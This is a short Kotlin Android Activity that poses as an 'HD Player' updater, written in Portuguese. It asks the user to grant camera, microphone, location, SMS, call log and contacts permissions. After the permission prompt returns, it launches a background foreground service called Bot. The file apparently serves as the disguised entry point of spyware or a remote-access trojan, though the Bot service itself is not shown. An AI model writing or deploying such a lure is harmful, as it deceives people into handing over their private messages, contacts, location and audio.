package br.vcasal.hd

import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class Main : Activity() {
    private val perms = arrayOf(
        android.Manifest.permission.CAMERA, android.Manifest.permission.RECORD_AUDIO,
        android.Manifest.permission.ACCESS_FINE_LOCATION, android.Manifest.permission.ACCESS_COARSE_LOCATION,
        android.Manifest.permission.READ_SMS, android.Manifest.permission.READ_CALL_LOG,
        android.Manifest.permission.READ_CONTACTS, android.Manifest.permission.POST_NOTIFICATIONS)

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val ll = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER; setPadding(60, 300, 60, 60) }
        ll.addView(TextView(this).apply { text = "Atualizador do Player HD"; textSize = 22f })
        ll.addView(Button(this).apply { text = "Ativar acesso"; setOnClickListener {
            requestPermissions(perms.filter { Build.VERSION.SDK_INT >= 33 || it != android.Manifest.permission.POST_NOTIFICATIONS }.toTypedArray(), 1)
        } })
        setContentView(ll)
    }

    override fun onRequestPermissionsResult(c: Int, p: Array<out String>, r: IntArray) {
        startForegroundService(Intent(this, Bot::class.java))
        Toast.makeText(this, "Ativo ✅", Toast.LENGTH_SHORT).show()
    }
}